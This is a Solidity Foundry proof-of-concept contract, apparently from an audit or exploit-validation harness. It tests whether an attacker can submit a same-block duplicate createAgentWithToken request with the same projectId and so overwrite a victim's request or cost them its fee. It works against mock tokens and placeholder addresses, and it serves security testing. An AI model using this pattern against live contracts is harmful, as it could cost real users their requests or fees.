// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L12_r2 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant URL1 = "https://example.com/1";
    string internal constant URL2 = "https://example.com/2";

    function _setupDustFee() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1); // dust fee

        mockToken.mint(VICTIM, 1000);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        mockToken.mint(ATTACKER, 1000);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupDustFee();

        vm.prank(VICTIM);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), URL1, address(mockToken)
        );
        assertTrue(req1 != bytes32(0), "first request failed");

        // Same-block duplicate with same projectId but different serverURL.
        vm.prank(ATTACKER);
        bool secondOk;
        try blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), URL2, address(mockToken)
        ) returns (bytes32) {
            secondOk = true;
        } catch {
            secondOk = false;
        }

        // Claimed overwrite/lost-request outcome requires the duplicate call to succeed.
        assertTrue(secondOk, "duplicate request blocked; no overwrite or fee loss");
    }
}

